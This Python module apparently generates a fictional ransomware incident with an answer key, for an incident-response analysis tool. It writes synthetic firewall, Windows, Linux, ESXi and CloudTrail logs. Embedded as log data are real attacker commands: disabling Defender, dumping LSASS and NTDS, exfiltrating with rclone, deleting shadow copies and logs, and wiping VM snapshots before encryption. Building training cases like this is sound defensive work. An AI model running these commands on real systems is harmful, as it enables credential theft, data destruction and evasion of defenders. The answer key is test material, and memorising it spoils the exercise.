"""A made-up ransomware case with a known answer. All names and addresses are fictional
(documentation ranges 192.0.2.0/24, 198.51.100.0/24 and 203.0.113.0/24)."""
from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .evidence import Case

ATTACKER, DROP = "203.0.113.45", "198.51.100.77"
NOISE, EMPLOYEE, BACKUP = "192.0.2.200", "192.0.2.10", "198.51.100.200"
D0 = datetime(2026, 11, 14, tzinfo=timezone.utc)
LOCAL = timezone(timedelta(hours=-6))

TRUTH = {"entry_ip": ATTACKER, "entry_user": "svc-backup", "entry_host": "FGT-EDGE", "entry_time": "2026-11-14T02:41",
         "exfil_ip": DROP, "innocent": [EMPLOYEE, BACKUP]}


def at(h, m=0, s=0, day=0):
    return D0 + timedelta(days=day, hours=h, minutes=m, seconds=s)


def z(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def win(t, host, ch, eid, **data):
    return json.dumps({"Event": {"System": {
        "EventID": eid, "Channel": ch, "Computer": host, "EventRecordID": int(t.timestamp()),
        "TimeCreated": {"#attributes": {"SystemTime": z(t)}}}, "EventData": data}})


def make_logs(d: Path) -> list[tuple]:
    rnd = random.Random(7)
    d.mkdir(parents=True, exist_ok=True)

    def forti(t, **kv):
        lt = t.astimezone(LOCAL)
        return t, f'date={lt:%Y-%m-%d} time={lt:%H:%M:%S} tz="-0600" devname="FGT-EDGE" ' + \
            " ".join(f'{k}="{v}"' if isinstance(v, str) else f"{k}={v}" for k, v in kv.items())

    def vpn(t, ip, user, ok):
        return forti(t, logid="0101039424" if ok else "0101039426", type="event", subtype="vpn",
                     action="tunnel-up" if ok else "ssl-login-fail", remip=ip, user=user,
                     logdesc="SSL VPN tunnel up" if ok else "SSL VPN login fail")

    def flow(t, src, dst, sent, app="SSL"):
        return forti(t, logid="0000000013", type="traffic", subtype="forward", action="close", srcip=src, dstip=dst,
                     dstport=443, sentbyte=sent, rcvdbyte=sent // 50, app=app)

    fw = []
    for day in range(-6, 1):
        fw.append(vpn(at(14, rnd.randrange(50), day=day), EMPLOYEE, "m.ortiz", True))
        for _ in range(60):
            fw.append(flow(at(rnd.randrange(24), rnd.randrange(60), day=day), f"10.20.1.{rnd.randrange(20, 90)}",
                           f"192.0.2.{rnd.randrange(50, 99)}", rnd.randrange(2_000, 4_000_000)))
        for i in range(6):   # nightly off-site backup, legitimate and large
            fw.append(flow(at(5, i * 9, day=day), "10.20.1.12", BACKUP, 9_000_000_000, "HTTPS"))
    for i in range(48):
        fw.append(vpn(at(2, 10) + timedelta(seconds=35 * i), ATTACKER, rnd.choice(["admin", "backup", "svc-backup"]), False))
    fw.append(vpn(at(2, 41, 12), ATTACKER, "svc-backup", True))
    for i in range(16):
        fw.append(flow(at(20, 5) + timedelta(minutes=11 * i), "10.20.1.15", DROP, 2_900_000_000 + i * 1_000_000))
    fw.sort()
    (d / "fortigate.log").write_text("\n".join(x for _, x in fw) + "\n")

    sec, sysc = "Security", "System"
    ps = base64.b64encode("Set-MpPreference -DisableRealtimeMonitoring $true".encode("utf-16-le")).decode()
    fs = [win(at(13, i, day=-3), "FS01", sec, 4624, TargetUserName="m.ortiz", IpAddress="10.20.1.40", LogonType=3) for i in range(20)]
    p = lambda t, host, user, cmd, exe="C:\\Windows\\System32\\cmd.exe": win(  # noqa: E731
        t, host, sec, 4688, SubjectUserName=user, NewProcessName=exe, CommandLine=cmd)
    fs += [
        win(at(2, 58, 30), "FS01", sec, 4624, TargetUserName="svc-backup", IpAddress="10.99.0.23", LogonType=10),
        p(at(3, 4), "FS01", "svc-backup", 'net group "Domain Admins" /domain', "C:\\Windows\\System32\\net.exe"),
        p(at(3, 11), "FS01", "svc-backup", f"powershell.exe -nop -w hidden -enc {ps}"),
        win(at(3, 11, 4), "FS01", "Microsoft-Windows-Windows Defender/Operational", 5001),
        p(at(3, 26), "FS01", "svc-backup", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\d.bin full"),
        p(at(19, 32), "FS01", "adm-hale", '"C:\\ProgramData\\7z.exe" a -mx1 C:\\ProgramData\\fin.7z D:\\Shares\\Finance', "C:\\ProgramData\\7z.exe"),
        p(at(20, 3), "FS01", "adm-hale", "C:\\ProgramData\\rclone.exe copy C:\\ProgramData\\fin.7z drop:in --transfers 8", "C:\\ProgramData\\rclone.exe"),
        p(at(2, 12, day=1), "FS01", "adm-hale", "vssadmin.exe delete shadows /all /quiet"),
        win(at(2, 49, day=1), "FS01", sec, 1102, SubjectUserName="adm-hale"),
    ]
    dc = [win(at(9, i, day=-2), "DC01", sec, 4624, TargetUserName="adm-hale", IpAddress="10.20.1.31", LogonType=10) for i in range(2)]
    dc += [
        win(at(3, 52), "DC01", sec, 4624, TargetUserName="adm-hale", IpAddress="10.20.1.15", LogonType=10),
        p(at(4, 6), "DC01", "adm-hale", 'ntdsutil "ac i ntds" "ifm" "create full C:\\PerfLogs\\n" q q'),
        win(at(4, 19), "DC01", sec, 4720, SubjectUserName="adm-hale", TargetUserName="helpdesk2"),
        win(at(4, 20), "DC01", sec, 4728, SubjectUserName="adm-hale", TargetUserName="Domain Admins", MemberName="CN=helpdesk2"),
        win(at(4, 31), "DC01", sysc, 7045, ServiceName="AnyDesk Service", ImagePath="C:\\ProgramData\\AnyDesk\\AnyDesk.exe --service"),
    ]
    (d / "FS01.jsonl").write_text("\n".join(fs) + "\n")
    (d / "DC01.jsonl").write_text("\n".join(dc) + "\n")

    lx = []
    for i in range(140):     # internet noise that never got in
        t = at(0, 0, day=-2) + timedelta(minutes=17 * i)
        lx.append((t, f"sshd[{4000 + i}]: Failed password for invalid user {rnd.choice(['oracle', 'test', 'git', 'pi', 'ubuntu', 'ftp'])} from {NOISE} port {40000 + i} ssh2"))
    lx += [(at(15, 2, day=-1), "sshd[5100]: Accepted publickey for deploy from 10.20.1.40 port 50111 ssh2"),
           (at(5, 14), "sshd[5200]: Accepted password for adm-hale from 10.20.1.15 port 50222 ssh2"),
           (at(5, 17), "sudo:  adm-hale : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys"),
           (at(5, 41), "sudo:  adm-hale : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/rm -f /var/log/audit/audit.log")]
    lx.sort()
    (d / "web01-auth.log").write_text("".join(f"{t.astimezone(LOCAL):%b %e %H:%M:%S} web01 {m}\n" for t, m in lx))

    esx = [(at(2, 20, day=1), "Hostd[2100]: info hostd[2101] [Originator@6876] Event 501 : User root@10.20.1.15 logged in as VMware-client"),
           (at(2, 21, day=1), "Hostd[2100]: info hostd[2101] [Originator@6876] Event 502 : SSH access has been enabled."),
           (at(2, 22, day=1), "sshd[2200]: Accepted keyboard-interactive/pam for root from 10.20.1.15 port 51002 ssh2"),
           (at(2, 24, day=1), "shell[2210]: [root]: esxcli system settings advanced set -o /User/execInstalledOnly -i 0"),
           (at(2, 27, day=1), "shell[2210]: [root]: for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/snapshot.removeall $i; vim-cmd vmsvc/power.off $i; done"),
           (at(2, 31, day=1), "shell[2210]: [root]: chmod +x /tmp/upd; /tmp/upd /vmfs/volumes"),
           (at(2, 44, day=1), "shell[2210]: [root]: rm -f /var/log/shell.log")]
    (d / "esx01.log").write_text("".join(f"{z(t)} In(14) {m}\n" for t, m in esx))

    def api(t, name, user, ip, params=None, add=None, resp=None, err=None):
        return {"eventTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventName": name, "sourceIPAddress": ip,
                "userIdentity": {"type": "IAMUser", "userName": user, "accessKeyId": "AKIAEXAMPLEOLD000001"},
                "requestParameters": params, "responseElements": resp, "additionalEventData": add,
                "userAgent": "aws-cli/2.17", **({"errorCode": err} if err else {})}
    ct = [api(at(10, i, day=-4 + i % 4), "GetObject", "etl-prod", "10.20.1.60", {"bucketName": "example-reports", "key": f"r{i}"},
              {"bytesTransferredOut": 40_000}) for i in range(30)]
    ct += [api(at(6, 10), "GetCallerIdentity", "backup-sync", ATTACKER),
           api(at(6, 12), "ListBuckets", "backup-sync", ATTACKER),
           api(at(6, 15), "CreateAccessKey", "backup-sync", ATTACKER, {"userName": "backup-sync"},
               resp={"accessKey": {"accessKeyId": "AKIAEXAMPLENEW000002", "userName": "backup-sync"}}),
           api(at(6, 16), "StopLogging", "backup-sync", ATTACKER, {"name": "org-trail"}, err="AccessDenied")]
    ct += [api(at(6, 20) + timedelta(seconds=4 * i), "GetObject", "backup-sync", ATTACKER,
               {"bucketName": "example-hr-archive", "key": f"2025/{i}.zip"}, {"bytesTransferredOut": 21_000_000}) for i in range(150)]
    (d / "cloudtrail.json").write_text(json.dumps({"Records": ct}))

    return [("fortigate.log", "fortigate", "FGT-EDGE", {"tz": "-06:00"}), ("FS01.jsonl", "windows", "FS01", {}),
            ("DC01.jsonl", "windows", "DC01", {}), ("web01-auth.log", "linux", "web01", {"tz": "-06:00", "year": 2026}),
            ("esx01.log", "esxi", "esx01", {}), ("cloudtrail.json", "cloudtrail", "aws-prod", {})]


def make_case(root: Path) -> Case:
    specs = make_logs(root / "source_logs")
    case = Case.create(root / "case", "IR-DEMO-001", "Example Manufacturing (fictional)", "Demo Analyst",
                       known_good={f"{BACKUP}/32": "Off-site backup provider, confirmed by customer IT"})
    for name, kind, host, kw in specs:
        case.add_evidence(root / "source_logs" / name, kind, host, **kw)
    return case
